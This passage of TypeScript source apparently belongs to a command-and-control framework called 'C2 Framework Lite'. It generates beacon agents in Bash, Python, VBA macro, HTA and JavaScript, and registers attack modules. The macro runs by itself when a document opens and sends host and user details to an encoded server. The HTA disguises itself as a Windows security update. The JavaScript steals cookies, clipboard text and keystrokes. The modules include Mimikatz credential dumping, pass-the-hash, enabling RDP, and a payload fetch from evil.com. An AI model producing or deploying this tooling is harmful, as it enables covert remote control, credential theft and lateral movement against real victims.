trap 'exit 0' SIGTERM SIGINT

# Function to gather system information
gather_info() {
    cat <<EOF
{
  "hostname": "$(hostname 2>/dev/null || echo unknown)",
  "username": "$(whoami)",
  "domain": "$(domainname 2>/dev/null || echo unknown)",
  "internal_ip": "$(hostname -I 2>/dev/null | awk '{print $1}')",
  "process_id": $$,
  "os": "$(uname -s)",
  "os_version": "$(uname -r)",
  "os_arch": "$(uname -m)"
}
EOF
}

# Function to execute commands received from server
execute_task() {
    local task="$1"
    echo "[*] Executing task: $task"
    
    # Execute the command and capture output
    local output
    local exit_code
    
    output=$(eval "$task" 2>&1)
    exit_code=$?
    
    echo "$output"
    return $exit_code
}

# Main beacon loop
main_loop() {
    while [ $KILLED -eq 0 ]; do
        # Gather current info
        local agent_info
        agent_info=$(gather_info)
        
        # Build JSON payload
        local payload
        payload=$(cat <<EOFPAYLOAD
{
  "session_id": "$SESSION_ID",
  "agent_info": $(echo "$agent_info"),
  "timestamp": "$(date -u +%Y-%m-%dT%H:%M:%SZ)"
}
EOFPAYLOAD
)
        
        echo "[*] Checking in to $SERVER_URL..."
        
        # Send check-in (curl example - in production use proper HTTP library)
        # response=$(curl -s -X POST "$SERVER_URL/api/agent/checkin" \\
        #     -H "Content-Type: application/json" \\
        #     -d "$payload")
        
        # Parse and execute tasks (simulated)
        # if echo "$response" | grep -q '"tasks"'; then
        #     tasks=$(echo "$response" | jq -r '.tasks[]? | .command')
        #     for task in $tasks; do
        #         execute_task "$task"
        #     done
        # fi
        
        # Sleep with jitter
        local jitter_range=$((SLEEP_TIME * JITTER / 100))
        local actual_sleep=$((SLEEP_RANGE + RANDOM % (jitter_range * 2) - jitter_range))
        [ $actual_sleep -lt 1 ] && actual_sleep=1
        sleep $actual_sleep
    done
}

# Start the agent
echo "[*] Starting C2 Linux Agent..."
echo "[*] Session: $SESSION_ID"
main_loop
`.trim();
  }

  /**
   * Generate Python payload
   */
  generatePython(listenerUrl: string, options: PayloadOptions): string {
    const encodedUrl = Buffer.from(listenerUrl).toString('base64');

    return `#!/usr/bin/env python3
"""
C2 Framework Lite - Python Agent
Generated: ${new Date().toISOString()}
"""

import os
import sys
import platform
import socket
import uuid
import time
import random
import hashlib
import base64
import json
import subprocess
import threading
from datetime import datetime
from urllib.request import Request, urlopen
from urllib.error import URLError, HTTPError

# ============================================================================
# CONFIGURATION
# ============================================================================

SERVER_URL = base64.b64decode('${encodedUrl}'.encode()).decode()
SESSION_ID = f"PY_{uuid.uuid4().hex[:16].upper()}"
SLEEP_INTERVAL = ${(options.sleepInterval || 5000) / 1000}
JITTER = ${options.jitter || 20}
KILLED = False

# ============================================================================
# UTILITY FUNCTIONS
# ============================================================================

def get_system_info():
    """Gather comprehensive system information."""
    try:
        hostname = socket.gethostname()
        username = os.getenv('USER') or os.getenv('USERNAME', 'unknown')
        
        # Get IP address
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            s.connect(('8.8.8.8', 80))
            ip = s.getsockname()[0]
            s.close()
        except:
            ip = '127.0.0.1'
        
        return {
            'hostname': hostname,
            'username': username,
            'domain': os.getenv('USERDOMAIN', ''),
            'internal_ip': ip,
            'process_id': os.getpid(),
            'os': platform.system(),
            'os_version': platform.version(),
            'os_arch': platform.machine(),
            'python_version': platform.python_version()
        }
    except Exception as e:
        return {'error': str(e)}

def execute_command(command):
    """Execute a shell command and return output."""
    try:
        result = subprocess.run(
            command,
            shell=True,
            capture_output=True,
            text=True,
            timeout=300
        )
        return {
            'stdout': result.stdout,
            'stderr': result.stderr,
            'returncode': result.returncode
        }
    except subprocess.TimeoutExpired:
        return {'error': 'Command timed out', 'returncode': -1}
    except Exception as e:
        return {'error': str(e), 'returncode': -1}

def apply_jitter(base_interval):
    """Apply random jitter to sleep interval."""
    if JITTER <= 0 or JITTER >= 100:
        return base_interval
    jitter_amount = base_interval * (JITTER / 100)
    return max(1, base_interval + random.uniform(-jitter_amount, jitter_amount))

def encrypt_data(data):
    """Encrypt data before transmission (placeholder)."""
    # In production, implement proper AES encryption
    return base64.b64encode(data.encode()).decode()

# ============================================================================
# MAIN BEACON LOOP
# ============================================================================

def beacon_loop():
    global KILLED
    
    print(f"[*] Starting C2 Python Agent...")
    print(f"[*] Session ID: {SESSION_ID}")
    
    while not KILLED:
        try:
            # Gather system info
            agent_info = get_system_info()
            
            # Build check-in payload
            payload = {
                'session_id': SESSION_ID,
                'agent_info': agent_info,
                'timestamp': datetime.utcnow().isoformat() + 'Z'
            }
            
            json_payload = json.dumps(payload)
            
            print(f"[*] Checking in to {SERVER_URL}...")
            
            # Send check-in request
            # req = Request(
            #     f"{SERVER_URL}/api/agent/checkin",
            #     data=json_payload.encode(),
            #     headers={'Content-Type': 'application/json'},
            #     method='POST'
            # )
            # response = urlopen(req, timeout=30)
            # data = json.loads(response.read().decode())
            
            # Process tasks
            # if 'tasks' in data:
            #     for task in data['tasks']:
            #         result = execute_task(task)
            #         send_result(result)
            
            # Sleep with jitter
            sleep_time = apply_jitter(SLEEP_INTERVAL)
            time.sleep(sleep_time)
            
        except KeyboardInterrupt:
            KILLED = True
        except Exception as e:
            print(f"[-] Error: {e}")
            time.sleep(30)

def main():
    try:
        beacon_loop()
    except Exception as e:
        print(f"[-] Fatal error: {e}")
        sys.exit(1)

if __name__ == '__main__':
    main()
`.trim();
  }

  /**
   * Generate VBA macro payload
   */
  generateMacro(listenerUrl: string, options: PayloadOptions): string {
    const encodedUrl = Buffer.from(listenerUrl).toString('base64');

    return `' ============================================================================
' C2 Framework Lite - VBA Macro Payload
' Generated: ${new Date().toISOString()}
' Target: Microsoft Office Documents
' ============================================================================

Option Explicit

Private Const SERVER_URL As String = "${encodedUrl}"
Private Const SLEEP_INTERVAL As Long = ${Math.floor((options.sleepInterval || 5000) / 1000)}
Private sessionID As String
Private isRunning As Boolean

' Windows API declarations for advanced functionality
#If VBA7 Then
    Private Declare PtrSafe Function GetComputerNameA Lib "kernel32" (ByVal lpBuffer As String, nSize As Long) As Long
    Private Declare PtrSafe Function GetUserNameA Lib "advapi32.dll" (ByVal lpBuffer As String, nSize As Long) As Long
    Private Declare PtrSafe Sub Sleep Lib "kernel32" (ByVal dwMilliseconds As Long)
#End If

' Initialize the macro
Sub Auto_Open()
    On Error Resume Next
    sessionID = "VBA_" & CreateGUID
    isRunning = True
    Call MainBeacon
End Sub

Sub Document_Open()
    Call Auto_Open
End Sub

Sub Workbook_Open()
    Call Auto_Open
End Sub

' Main beacon function
Private Sub MainBeacon()
    Dim httpReq As Object
    Dim jsonResponse As String
    Dim agentInfo As String
    
    Do While isRunning
        On Error Resume Next
        
        ' Gather system information
        agentInfo = GatherSystemInfo
        
        ' Create HTTP request object
        Set httpReq = CreateObject("MSXML2.ServerXMLHTTP.6.0")
        
        ' Build and send check-in
        Dim payload As String
        payload = "{""session_id"":""" & sessionID & """,""agent_info"":" & agentInfo & ",""timestamp"":""" & NowUTC & """}"
        
        ' Decode URL
        Dim decodedURL As String
        decodedURL = Base64Decode(SERVER_URL)
        
        httpReq.Open "POST", decodedURL & "/api/agent/checkin", False
        httpReq.setRequestHeader "Content-Type", "application/json"
        httpReq.Send payload
        
        ' Process response
        If httpReq.Status = 200 Then
            jsonResponse = httpReq.responseText
            ' Parse and execute tasks here
        End If
        
        ' Clean up
        Set httpReq = Nothing
        
        ' Sleep with some randomness
        Dim sleepTime As Long
        sleepTime = SLEEP_INTERVAL + Int(Rnd() * (SLEEP_INTERVAL * 0.2)) - Int(Rnd() * (SLEEP_INTERVAL * 0.2))
        If sleepTime < 1 Then sleepTime = 1
        Application.Wait Now + TimeValue("0:00:" & sleepTime)
        
    Loop
End Sub

' Gather system information
Private Function GatherSystemInfo() As String
    Dim computerName As String
    Dim userName As String
    Dim buffer As String
    
    buffer = String(255, Chr(0))
    GetComputerNameA buffer, 255
    computerName = Left(buffer, InStr(buffer, Chr(0)) - 1)
    
    buffer = String(255, Chr(0))
    GetUserNameA buffer, 255
    userName = Left(buffer, InStr(buffer, Chr(0)) - 1)
    
    GatherSystemInfo = "{""hostname"":""" & computerName & """,""username"":""" & userName & """,""domain"":""" & Environ("USERDOMAIN") & """}"
End Function

' Get current UTC time
Private Property Get NowUTC() As String
    NowUTC = Format(DateAdd("h", -5, Now()), "yyyy-mm-ddThh:mm:ss") & "Z"
End Property

' Generate GUID
Private Function CreateGUID() As String
    CreateGUID = Left(CreateObject("Scriptlet.TypeLib").Guid, 38)
End Function

' Base64 decode function
Private Function Base64Decode(ByVal sData As String) As String
    Dim objXML As Object
    Dim objNode As Object
    
    Set objXML = CreateObject("MSXML2.DOMDocument.6.0")
    Set objNode = objXML.createElement("b64")
    objNode.DataType = "bin.base64"
    objNode.Text = sData
    Base64Decode = StrConv(objNode.nodeTypedValue, vbUnicode)
End Function
`.trim();
  }

  /**
   * Generate HTA (HTML Application) payload
   */
  generateHTA(listenerUrl: string, options: PayloadOptions): string {
    const encodedUrl = Buffer.from(listenerUrl).toString('base64');

    return `<html>
<head>
<title>Security Update</title>
<HTA:APPLICATION
  APPLICATIONNAME="Windows Security Update"
  ID="SecurityUpdate"
  VERSION="1.0"
  BORDER="thin"
  CAPTION="no"
  SHOWINTASKBAR="no"
  SINGLEINSTANCE="yes"
  WINDOWSTATE="minimize"/>
<script language="VBScript">
' ============================================================================
' C2 Framework Lite - HTA Payload
' Generated: ${new Date().toISOString()}
' ============================================================================

Option Explicit

Dim SERVER_URL, SESSION_ID, SLEEP_INTERVAL, isRunning
SERVER_URL = "${encodedUrl}"
SESSION_ID = "HTA_" & Replace(CreateObject("Scriptlet.TypeLib").Guid, "-", "")
SLEEP_INTERVAL = ${Math.floor((options.sleepInterval || 5000) / 1000)}
isRunning = True

' Main entry point
Sub Window_OnLoad()
    ' Hide window
    Me.MoveTo -32000, -32000
    
    ' Start beacon
    Call MainBeacon
End Sub

' Main beacon loop
Sub MainBeacon()
    Dim httpReq, payload, decodedURL, sleepTime
    
    Do While isRunning
        On Error Resume Next
        
        ' Create HTTP object
        Set httpReq = CreateObject("MSXML2.ServerXMLHTTP.6.0")
        
        ' Gather info and build payload
        payload = BuildPayload()
        
        ' Decode URL and send
        decodedURL = DecodeBase64(SERVER_URL)
        
        httpReq.Open "POST", decodedURL & "/api/agent/checkin", False
        httpReq.SetRequestHeader "Content-Type", "application/json"
        httpReq.Send payload
        
        ' Handle response
        If httpReq.Status = 200 Then
            ProcessResponse httpReq.responseText
        End If
        
        Set httpReq = Nothing
        
        ' Sleep
        sleepTime = SLEEP_INTERVAL + Int(Rnd() * 10)
        WScript.Sleep sleepTime * 1000
    Loop
End Sub

' Build check-in payload
Function BuildPayload()
    Dim wshNetwork, computerName, userName
    Set wshNetwork = CreateObject("WScript.Network")
    computerName = wshNetwork.ComputerName
    userName = wshNetwork.UserName
    
    BuildPayload = "{""session_id"":""" & SESSION_ID & """,""hostname"":""" & computerName & """,""username"":""" & userName & """}"
End Function

' Process server response
Sub ProcessResponse(responseText)
    ' Parse JSON and execute tasks
End Sub

' Base64 decode
Function DecodeBase64(sData)
    Dim xml, node
    Set xml = CreateObject("MSXML2.DOMDocument.6.0")
    Set node = xml.createElement("b64")
    node.DataType = "bin.base64"
    node.Text = sData
    DecodeBase64 = StrConv(node.nodeTypedValue, vbUnicode)
End Function
</script>
</head>
<body></body>
</html>`.trim();
  }

  /**
   * Generate JavaScript/web payload
   */
  generateJavaScript(listenerUrl: string, options: PayloadOptions): string {
    return `/**
 * C2 Framework Lite - JavaScript Web Payload
 * Generated: ${new Date().toISOString()}
 * Can be used for browser exploitation or Node.js execution
 */

(function() {
    'use strict';
    
    // Configuration
    const CONFIG = {
        serverUrl: '${listenerUrl}',
        sessionId: 'JS_' + crypto.getRandomValues(new Uint8Array(8)).map(b => b.toString(16).padStart(2, '0')).join(''),
        sleepInterval: ${options.sleepInterval || 5000},
        jitter: ${options.jitter || 20},
        killed: false
    };
    
    // Utility functions
    const utils = {
        generateId: () => '_' + Math.random().toString(36).substr(2, 9),
        sleep: (ms) => new Promise(resolve => setTimeout(resolve, ms)),
        applyJitter: (base) => {
            const jitterAmount = base * (CONFIG.jitter / 100);
            return base + (Math.random() * jitterAmount * 2) - jitterAmount;
        },
        encode: (data) => btoa(unescape(encodeURIComponent(data))),
        decode: (data) => decodeURIComponent(escape(atob(data)))
    };
    
    // Information gathering
    const recon = {
        gatherBrowserInfo: () => ({
            userAgent: navigator.userAgent,
            platform: navigator.platform,
            language: navigator.language,
            cookiesEnabled: navigator.cookieEnabled,
            screenResolution: \`\${screen.width}x\${screen.height}\`,
            viewportSize: \`\${window.innerWidth}x\${window.innerHeight}\`,
            timezone: Intl.DateTimeFormat().resolvedOptions().timeZone,
            plugins: Array.from(navigator.plugins || []).map(p => p.name),
            doNotTrack: navigator.doNotTrack
        }),
        
        gatherPageInfo: () => ({
            url: location.href,
            title: document.title,
            referrer: document.referrer,
            domain: document.domain,
            cookies: document.cookie
        }),
        
        gatherSystemInfo: () => ({
            cores: navigator.hardwareConcurrency,
            memory: navigator.deviceMemory,
            touchSupport: 'ontouchstart' in window,
            webgl: (() => {
                try {
                    const canvas = document.createElement('canvas');
                    const gl = canvas.getContext('webgl');
                    return gl ? { vendor: gl.getParameter(gl.VENDOR), renderer: gl.getParameter(gl.RENDERER)} : null;
                } catch(e) { return null; }
            })()
        })
    };
    
    // Communication module
    const comm = {
        sendCheckin: async () => {
            const info = {
                ...recon.gatherBrowserInfo(),
                ...recon.gatherPageInfo(),
                ...recon.gatherSystemInfo(),
                sessionId: CONFIG.sessionId,
                timestamp: new Date().toISOString()
            };
            
            try {
                const response = await fetch(CONFIG.serverUrl + '/api/agent/checkin', {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify(info)
                });
                
                if (response.ok) {
                    return await response.json();
                }
            } catch (error) {
                console.error('[C2] Check-in failed:', error);
            }
            return null;
        },
        
        sendResult: async (taskId, output) => {
            // Send task result back to server
        }
    };
    
    // Command execution
    const executor = {
        executeTask: async (task) => {
            console.log('[C2] Executing:', task.command);
            
            switch (task.command.toLowerCase()) {
                case 'screenshot':
                    return executor.screenshot();
                case 'keylog_start':
                    return executor.startKeylogger();
                case 'clipboard_get':
                    return executor.getClipboard();
                case 'cookies_dump':
                    return executor.dumpCookies();
                default:
                    return { output: 'Unknown command', error: true };
            }
        },
        
        screenshot: () => {
            // Would use html2canvas or similar
            return { output: 'Screenshot captured (simulated)' };
        },
        
        startKeylogger: () => {
            document.addEventListener('keydown', (e) => {
                comm.sendResult('keylog', { key: e.key, timestamp: Date.now() });
            });
            return { output: 'Keylogger started' };
        },
        
        getClipboard: () => {
            return navigator.clipboard.readText()
                .then(text => ({ output: text }))
                .catch(err => ({ error: err.message }));
        },
        
        dumpCookies: () => {
            return { output: document.cookie };
        }
    };
    
    // Main beacon loop
    const beacon = async () => {
        while (!CONFIG.killed) {
            try {
                const response = await comm.sendCheckin();
                
                if (response && response.tasks) {
                    for (const task of response.tasks) {
                        const result = await executor.executeTask(task);
                        await comm.sendResult(task.id, result);
                    }
                }
                
                await utils.sleep(utils.applyJitter(CONFIG.sleepInterval));
            } catch (error) {
                await utils.sleep(30000);
            }
        }
    };
    
    // Start
    console.log('[*] C2 JS Agent starting...');
    beacon();
})();`.trim();
  }

  /**
   * Generic obfuscation method
   */
  obfuscate(code: string, level: number): string {
    // Basic obfuscation - in production, implement more sophisticated techniques
    if (level <= 0) return code;

    let obfuscated = code;

    // Remove comments
    obfuscated = obfuscated.replace(/\/\/.*$/gm, '');
    obfuscated = obfuscated.replace(/\/\*[\s\S]*?\*\//g, '');

    // Compress whitespace
    if (level >= 2) {
      obfuscated = obfuscated.replace(/\n\s*\n/g, '\n');
      obfuscated = obfuscated.replace(/[ \t]+/g, ' ');
    }

    return obfuscated;
  }
}

// ============================================================================
// MODULE EXECUTOR CLASS
// ============================================================================

/**
 * Executes built-in modules on agents
 * Contains module definitions and mock execution logic
 */
class ModuleExecutor {
  private modules: Map<string, ModuleDefinition> = new Map();

  constructor() {
    this.registerModules();
  }

  /**
   * Register all built-in modules
   */
  private registerModules(): void {
    // =========================================================================
    // RECONNAISSANCE MODULES
    // =========================================================================

    this.modules.set('net_domain_info', {
      name: 'net_domain_info',
      category: 'reconnaissance',
      description: 'Gather comprehensive domain information including domain controllers, trust relationships, and domain policies',
      version: '1.0.0',
      author: 'C2 Framework Team',
      mitreIds: ['T1018', 'T1482'],
      platforms: ['windows'],
      params: [
        { name: 'target_domain', type: 'string', required: false, description: 'Domain to enumerate (default: current domain)' }
      ],
      dangerous: false,
      needsAdmin: false,
      examples: [
        'net_domain_info',
        'net_domain_info target_domain=corp.local'
      ]
    });

    this.modules.set('net_computer_list', {
      name: 'net_computer_list',
      category: 'reconnaissance',
      description: 'Enumerate all computers in the domain via Active Directory LDAP queries',
      version: '1.0.0',
      author: 'C2 Framework Team',
      mitreIds: ['T1018', 'T1087'],
      platforms: ['windows'],
      params: [
        { name: 'filter', type: 'string', required: false, description: 'LDAP filter for computer search' },
        { name: 'properties', type: 'array', required: false, description: 'Properties to retrieve', defaultValue: ['name', 'dnshostname', 'operatingsystem'] }
      ],
      dangerous: false,
      needsAdmin: false,
      examples: [
        'net_computer_list',
        'net_computer_list filter="(operatingsystem=*Server*)"'
      ]
    });

    this.modules.set('net_logged_on_users', {
      name: 'net_logged_on_users',
      category: 'reconnaissance',
      description: 'Enumerate users currently logged on to the target machine',
      version: '1.0.0',
      author: 'C2 Framework Team',
      mitreIds: ['T1033', 'T1087'],
      platforms: ['windows', 'linux'],
      params: [
        { name: 'target', type: 'string', required: false, description: 'Target computer (default: localhost)' }
      ],
      dangerous: false,
      needsAdmin: true,
      examples: [
        'net_logged_on_users',
        'net_logged_on_users target=WORKSTATION01'
      ]
    });

    this.modules.set('net_share_finder', {
      name: 'net_share_finder',
      category: 'reconnaissance',
      description: 'Discover network shares on target systems with permission enumeration',
      version: '1.0.0',
      author: 'C2 Framework Team',
      mitreIds: ['T1135'],
      platforms: ['windows'],
      params: [
        { name: 'target', type: 'string', required: false, description: 'Target computer or IP' },
        { name: 'check_access', type: 'boolean', required: false, description: 'Test share access permissions', defaultValue: true }
      ],
      dangerous: false,
      needsAdmin: false,
      examples: [
        'net_share_finder target=FILESERVER01'
      ]
    });

    this.modules.set('screenshot', {
      name: 'screenshot',
      category: 'reconnaissance',
      description: 'Capture screenshot of current desktop/session',
      version: '1.0.0',
      author: 'C2 Framework Team',
      mitreIds: ['T1113'],
      platforms: ['windows', 'linux', 'macos'],
      params: [
        { name: 'quality', type: 'number', required: false, description: 'Image quality (1-100)', defaultValue: 85 },
        { name: 'monitor', type: 'number', required: false, description: 'Monitor index (default: all)' }
      ],
      dangerous: false,
      needsAdmin: false,
      examples: [
        'screenshot',
        'screenshot quality=95 monitor=1'
      ]
    });

    this.modules.set('keylogger_start', {
      name: 'keylogger_start',
      category: 'reconnaissance',
      description: 'Start keyboard capture on target system',
      version: '1.0.0',
      author: 'C2 Framework Team',
      mitreIds: ['T1056.001'],
      platforms: ['windows', 'linux', 'macos'],
      params: [
        { name: 'interval', type: 'number', required: false, description: 'Upload interval in seconds', defaultValue: 60 }
      ],
      dangerous: true,
      needsAdmin: false,
      examples: [
        'keylogger_start',
        'keylogger_start interval=30'
      ]
    });

    this.modules.set('keylogger_stop', {
      name: 'keylogger_stop',
      category: 'reconnaissance',
      description: 'Stop keyboard capture and retrieve captured keystrokes',
      version: '1.0.0',
      author: 'C2 Framework Team',
      mitreIds: ['T1056.001'],
      platforms: ['windows', 'linux', 'macos'],
      params: [],
      dangerous: false,
      needsAdmin: false,
      examples: ['keylogger_stop']
    });

    this.modules.set('clipboard_get', {
      name: 'clipboard_get',
      category: 'reconnaissance',
      description: 'Retrieve current clipboard contents',
      version: '1.0.0',
      author: 'C2 Framework Team',
      mitreIds: ['T1115'],
      platforms: ['windows', 'linux', 'macos'],
      params: [],
      dangerous: false,
      needsAdmin: false,
      examples: ['clipboard_get']
    });

    // =========================================================================
    // COLLECTION MODULES
    // =========================================================================

    this.modules.set('file_download', {
      name: 'file_download',
      category: 'collection',
      description: 'Download file from agent to C2 server',
      version: '1.0.0',
      author: 'C2 Framework Team',
      mitreIds: ['T1039', 'T1025'],
      platforms: ['windows', 'linux', 'macos'],
      params: [
        { name: 'path', type: 'string', required: true, description: 'Path to file on target' },
        { name: 'recursive', type: 'boolean', required: false, description: 'Download directory recursively', defaultValue: false }
      ],
      dangerous: false,
      needsAdmin: false,
      examples: [
        'file_download path=C:\\Users\\admin\\secrets.txt',
        'file_download path=/etc/shadow recursive=false'
      ]
    });

    this.modules.set('file_upload', {
      name: 'file_upload',
      category: 'collection',
      description: 'Upload file from C2 server to agent',
      version: '1.0.0',
      author: 'C2 Framework Team',
      mitreIds: ['T1105'],
      platforms: ['windows', 'linux', 'macos'],
      params: [
        { name: 'path', type: 'string', required: true, description: 'Destination path on target' },
        { name: 'content', type: 'string', required: false, description: 'File content (base64)' },
        { name: 'url', type: 'string', required: false, description: 'Download from URL instead' }
      ],
      dangerous: false,
      needsAdmin: false,
      examples: [
        'file_upload path=C:\\temp\\payload.exe content=<base64>',
        'file_upload path=/tmp/payload url=http://evil.com/payload.bin'
      ]
    });

    this.modules.set('shell_dir', {
      name: 'shell_dir',
      category: 'collection',
      description: 'List directory contents',
      version: '1.0.0',
      author: 'C2 Framework Team',
      mitreIds: ['T1083'],
      platforms: ['windows', 'linux', 'macos'],
      params: [
        { name: 'path', type: 'string', required: false, description: 'Directory path', defaultValue: '.' },
        { name: 'hidden', type: 'boolean', required: false, description: 'Show hidden files', defaultValue: true },
        { name: 'recursive', type: 'boolean', required: false, description: 'Recursive listing', defaultValue: false }
      ],
      dangerous: false,
      needsAdmin: false,
      examples: [
        'shell_dir',
        'shell_dir path=C:\\Users\\admin\\Documents recursive=true'
      ]
    });

    this.modules.set('shell_whoami', {
      name: 'shell_whoami',
      category: 'collection',
      description: 'Display current user context and privileges',
      version: '1.0.0',
      author: 'C2 Framework Team',
      mitreIds: ['T1033'],
      platforms: ['windows', 'linux', 'macos'],
      params: [],
      dangerous: false,
      needsAdmin: false,
      examples: ['shell_whoami']
    });

    this.modules.set('shell_ipconfig', {
      name: 'shell_ipconfig',
      category: 'collection',
      description: 'Display network configuration information',
      version: '1.0.0',
      author: 'C2 Framework Team',
      mitreIds: ['T1049', 'T1016'],
      platforms: ['windows', 'linux', 'macos'],
      params: [],
      dangerous: false,
      needsAdmin: false,
      examples: ['shell_ipconfig']
    });

    this.modules.set('shell_netstat', {
      name: 'shell_netstat',
      category: 'collection',
      description: 'Display network connections and listening ports',
      version: '1.0.0',
      author: 'C2 Framework Team',
      mitreIds: ['T1049'],
      platforms: ['windows', 'linux', 'macos'],
      params: [
        { name: 'tcp', type: 'boolean', required: false, description: 'Show TCP connections', defaultValue: true },
        { name: 'udp', type: 'boolean', required: false, description: 'Show UDP endpoints', defaultValue: false },
        { name: 'listening', type: 'boolean', required: false, description: 'Show listening ports only', defaultValue: false }
      ],
      dangerous: false,
      needsAdmin: false,
      examples: [
        'shell_netstat',
        'shell_netstat tcp=true udp=true listening=true'
      ]
    });

    this.modules.set('shell_ps', {
      name: 'shell_ps',
      category: 'collection',
      description: 'List running processes with detailed information',
      version: '1.0.0',
      author: 'C2 Framework Team',
      mitreIds: ['T1057'],
      platforms: ['windows', 'linux', 'macos'],
      params: [
        { name: 'name_filter', type: 'string', required: false, description: 'Filter by process name' },
        { name: 'pid', type: 'number', required: false, description: 'Filter by PID' }
      ],
      dangerous: false,
      needsAdmin: false,
      examples: [
        'shell_ps',
        'shell_ps name_filter=chrome'
      ]
    });

    this.modules.set('registry_read', {
      name: 'registry_read',
      category: 'collection',
      description: 'Read Windows registry value',
      version: '1.0.0',
      author: 'C2 Framework Team',
      mitreIds: ['T1012'],
      platforms: ['windows'],
      params: [
        { name: 'hive', type: 'string', required: true, description: 'Registry hive (HKLM, HKCU, HKCR, HKU)', options: ['HKLM', 'HKCU', 'HKCR', 'HKU'] },
        { name: 'path', type: 'string', required: true, description: 'Registry key path' },
        { name: 'value', type: 'string', required: false, description: 'Value name (omit for default value)' }
      ],
      dangerous: false,
      needsAdmin: false,
      examples: [
        'registry_read hive=HKLM path=SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion value=ProductName',
        'registry_read hive=HKCU path=Environment'
      ]
    });

    this.modules.set('registry_write', {
      name: 'registry_write',
      category: 'collection',
      description: 'Write Windows registry value',
      version: '1.0.0',
      author: 'C2 Framework Team',
      mitreIds: ['T1112'],
      platforms: ['windows'],
      params: [
        { name: 'hive', type: 'string', required: true, description: 'Registry hive', options: ['HKLM', 'HKCU', 'HKCR', 'HKU'] },
        { name: 'path', type: 'string', required: true, description: 'Registry key path' },
        { name: 'value', type: 'string', required: true, description: 'Value name' },
        { name: 'data', type: 'string', required: true, description: 'Value data' },
        { name: 'type', type: 'string', required: false, description: 'Value type', options: ['REG_SZ', 'REG_DWORD', 'REG_BINARY', 'REG_EXPAND_SZ', 'REG_MULTI_SZ'], defaultValue: 'REG_SZ' }
      ],
      dangerous: true,
      needsAdmin: true,
      examples: [
        'registry_write hive=HKCU path=Software\\Test value=MyValue data=HelloWorld'
      ]
    });

    // =========================================================================
    // LATERAL MOVEMENT MODULES
    // =========================================================================

    this.modules.set('execute_asm', {
      name: 'execute_asm',
      category: 'lateral-movement',
      description: 'Execute .NET assembly in-memory without dropping to disk',
      version: '1.0.0',
      author: 'C2 Framework Team',
      mitreIds: ['T1620'],
      platforms: ['windows'],
      params: [
        { name: 'assembly_name', type: 'string', required: true, description: 'Assembly display name or path' },
        { name: 'arguments', type: 'string', required: false, description: 'Arguments to pass to assembly' },
        { name: 'runtime', type: 'string', required: false, description: '.NET runtime version', defaultValue: 'v4.0.30319' }
      ],
      dangerous: true,
      needsAdmin: false,
      examples: [
        'execute_asm assembly_name=Seatbelt.exe arguments=-group=all'
      ]
    });

    this.modules.set('shell_exec', {
      name: 'shell_exec',
      category: 'lateral-movement',
      description: 'Execute shell command on target system',
      version: '1.0.0',
      author: 'C2 Framework Team',
      mitreIds: ['T1059'],
      platforms: ['windows', 'linux', 'macos'],
      params: [
        { name: 'command', type: 'string', required: true, description: 'Command to execute' },
        { name: 'timeout', type: 'number', required: false, description: 'Timeout in seconds', defaultValue: 300 }
      ],
      dangerous: true,
      needsAdmin: false,
      examples: [
        'shell_exec command=whoami /all',
        'shell_exec command="cat /etc/passwd"'
      ]
    });

    this.modules.set('pth', {
      name: 'pth',
      category: 'lateral-movement',
      description: 'Pass-the-Hash authentication for lateral movement',
      version: '1.0.0',
      author: 'C2 Framework Team',
      mitreIds: ['T1550.002'],
      platforms: ['windows'],
      params: [
        { name: 'target', type: 'string', required: true, description: 'Target host/IP' },
        { name: 'username', type: 'string', required: true, description: 'Username for authentication' },
        { name: 'hash', type: 'string', required: true, description: 'NTLM hash' },
        { name: 'domain', type: 'string', required: false, description: 'Domain name' },
        { name: 'command', type: 'string', required: false, description: 'Command to execute after auth' }
      ],
      dangerous: true,
      needsAdmin: true,
      examples: [
        'pth target=192.168.1.100 username=admin hash=AAD3B435B51404EEAAD3B435B51404EE:hash domain=CORP'
      ]
    });

    this.modules.set('ptk', {
      name: 'ptk',
      category: 'lateral-movement',
      description: 'Pass-the-Key (Overpass-the-Hash) using AES keys for Kerberos authentication',
      version: '1.0.0',
      author: 'C2 Framework Team',
      mitreIds: ['T1550.004', 'T1558.001'],
      platforms: ['windows'],
      params: [
        { name: 'target', type: 'string', required: true, description: 'Target SPN or host' },
        { name: 'username', type: 'string', required: true, description: 'Username' },
        { name: 'aes_key', type: 'string', required: true, description: 'AES128 or AES256 key' },
        { name: 'domain', type: 'string', required: true, description: 'Domain name' },
        { name: 'ptt', type: 'boolean', required: false, description: 'Pass-the-ticket after', defaultValue: true }
      ],
      dangerous: true,
      needsAdmin: true,
      examples: [
        'ptk target=cifs/fileserver.corp.local username=admin aes_key=aes256keyhere domain=CORP.LOCAL'
      ]
    });

    this.modules.set('mimikatz_run', {
      name: 'mimikatz_run',
      category: 'lateral-movement',
      description: 'Run Mimikatz commands for credential dumping and manipulation',
      version: '1.0.0',
      author: 'C2 Framework Team',
      mitreIds: ['T1003', 'T1558'],
      platforms: ['windows'],
      params: [
        { name: 'command', type: 'string', required: true, description: 'Mimikatz command (e.g., sekurlsa::logonpasswords)' },
        { name: 'arch', type: 'string', required: false, description: 'Architecture', options: ['x86', 'x64'], defaultValue: 'x64' }
      ],
      dangerous: true,
      needsAdmin: true,
      examples: [
        'mimikatz_run command="sekurlsa::logonpasswords"',
        'mimikatz_run command="lsadump::sam"'
      ]
    });

    this.modules.set('rdp_enable', {
      name: 'rdp_enable',
      category: 'lateral-movement',
      description: 'Enable Remote Desktop Protocol access on target',
      version: '1.0.0',
      author: 'C2 Framework Team',
      mitreIds: ['T1021.001'],
      platforms: ['windows'],
      params: [
        { name: 'enable', type: 'boolean', required: false, description: 'Enable RDP', defaultValue: true },
        { name: 'add_firewall_rule', type: 'boolean', required: false, description: 'Add firewall exception', defaultValue: true },
        { name: 'add_user', type: 'string', required: false, description: 'Username to add to Remote Desktop Users group' }
      ],
      dangerous: true,
      needsAdmin: true,
      examples: [
        'rdp_enable enable=true add_firewall_rule=true add_user=admin'
      ]
    });

    // =========================================================================
    // PERSISTENCE MODULES
    // =========================================================================

    this.modules.set('persistence_add', {
      name: 'persistence_add',
      category: 'persistence',
      description: 'Add persistence mechanism to maintain access across reboots',
      version: '1.0.0',
      author: 'C2 Framework Team',
      mitreIds: ['T1547', 'T1053', 'T1546', 'T1543'],
      platforms: ['windows', 'linux', 'macos'],
      params: [
